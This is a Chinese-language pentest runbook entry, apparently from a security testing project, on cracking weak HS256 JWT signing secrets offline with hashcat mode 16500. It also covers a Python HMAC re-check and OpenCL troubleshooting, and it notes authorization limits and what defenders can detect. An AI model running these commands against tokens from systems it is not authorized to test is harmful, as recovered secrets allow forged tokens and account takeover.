# JWT 弱 HS256 密钥字典验证（R-WEB-43）

- 服务：HTTP/API JWT 鉴权 ｜ 端口：`<PORT>` ｜ 动作：对本地捕获的 HS256 JWT 做授权字典验证并确认弱密钥条件 ｜ 工具：`hashcat`、`curl`、`jq` ｜ 适用系统与版本：hashcat 7.1.2（Linux，CPU OpenCL/PoCL 可用） ｜ 前提：获得授权；已拥有测试令牌；仅对自建靶场或明确授权令牌离线验证 ｜ 占位符：`<TARGET_IP>`、`<PORT>`、`<TOKEN_FILE>`、`<WORDLIST>`、`<POTFILE>`、`<CANDIDATE_SECRET>`、`<TOKEN>` ｜ 证据状态：靶场实测

## 采集令牌与离线字典验证

`curl -sS "http://<TARGET_IP>:<PORT>/jwt/token?user=alice&role=user" | jq -r '.token' > <TOKEN_FILE>`
条件：需要把授权测试账号的 JWT 保存为逐行文件、避免在命令行明文暴露令牌时使用。
作用：hashcat 的 16500 模式读取每行一个 JWT 的文本文件；`jq -r '.token'` 只取令牌字段，便于后续离线处理。
`hashcat -m 16500 -a 0 <TOKEN_FILE> <WORDLIST> --potfile-path <POTFILE> --force --quiet`
条件：本地有 CPU/GPU OpenCL 环境、字典规模和计算预算已评估且仅针对授权令牌时使用。
作用：模式 16500 为 JWT（HS256/HS384/HS512）字典攻击；`-a 0` 为字典模式，`--potfile-path` 隔离记录，`--force` 允许忽略设备告警。
`hashcat -m 16500 --show <TOKEN_FILE> --potfile-path <POTFILE>`
条件：需要查看已验证出的明文密钥与对应令牌时使用。
作用：只输出 potfile 中已命中的 `JWT:候选密钥` 行；若为空说明字典未命中或模式/文件有误。
`python3 -c 'import sys,hmac,hashlib; t=sys.argv[1].strip(); h,p,s=t.split("."); k=sys.argv[2].encode(); sig=hmac.new(k,(h+"."+p).encode(),hashlib.sha256).digest(); import base64; print(base64.urlsafe_b64encode(sig).rstrip(b"=").decode()==s)' "<TOKEN>" "<CANDIDATE_SECRET>"`
条件：需要用一个已知候选密钥离线复核 HMAC 签名、排除 hashcat 环境误报时使用。
作用：按 JWT 签名算法重算 HS256 签名并比较；本地已知候选密钥返回 `True`，错误候选返回 `False`。

## 环境失败与边界验证

`hashcat -m 16500 -a 0 <TOKEN_FILE> <WORDLIST> --potfile-path <POTFILE> --force`
条件：首次运行出现设备异常、需要看完整错误而非静默模式排查时使用。
作用：本地无 OpenCL 时曾报 `clGetPlatformIDs(): CL_PLATFORM_NOT_FOUND_KHR` 并以 255 退出；安装/映射 CPU OpenCL 运行库后该模式可正常执行。
`hashcat -I`
条件：需要确认 OpenCL 设备、驱动和可用 CPU/GPU 后端时使用。
作用：列出 hashcat 识别的设备；若没有设备需先配置 OpenCL（本地使用 PoCL CPU 后端完成验证），否则字典验证不会实际运行。

## 预期输出与失败分支

- 本地隔离靶场在 PoCL 环境下返回成功状态，`--show` 输出令牌与字典中的测试弱密钥；正确候选经 Python HMAC 复核为 `True`，错误候选为 `False`。
- 无 OpenCL 设备报 `CL_PLATFORM_NOT_FOUND_KHR` 且退出码 255；令牌文件为空、格式不是三段式、算法不是 HS 系列时 hashcat 可能提示无有效哈希。
- 字典未命中、密钥足够随机、令牌已过期或候选密钥错误时会得到 `Recovered........: 0/1` 或 `--show` 为空；这不等于令牌安全，只能说明当前字典未覆盖。
- 本测试仅做离线字典验证，不在线猜测、不提交密钥到仓库、不展示真实令牌；高成本字典或 GPU 资源消耗应在授权范围与预算内评估。

## 对应检测观测

- 服务端通常只观测到令牌签发与验证请求；离线爆破本身不产生网络流量，主要风险来自令牌泄露与弱密钥配置。
- 若使用高强度字典或重复尝试，认证日志可能出现大量签名失败、异常令牌、账户锁定或 401 增加。
- 主机侧 hashcat 会占用 CPU/GPU 并可能触发性能监控；自动化流水线应对包含 JWT 的制品、日志和截图做脱敏。

## 来源与许可

- 项目自行补写，MIT 许可；在 Kali GNU/Linux Rolling（WSL2）本地授权隔离靶场用 hashcat 7.1.2 + PoCL CPU OpenCL 实测 16500 字典模式、`--show` 与 Python HMAC 复核；未对外部目标进行在线验证；hashcat 为 MIT 许可，相关机制见 [JWT安全集成](../../JWT安全集成/README.md)。
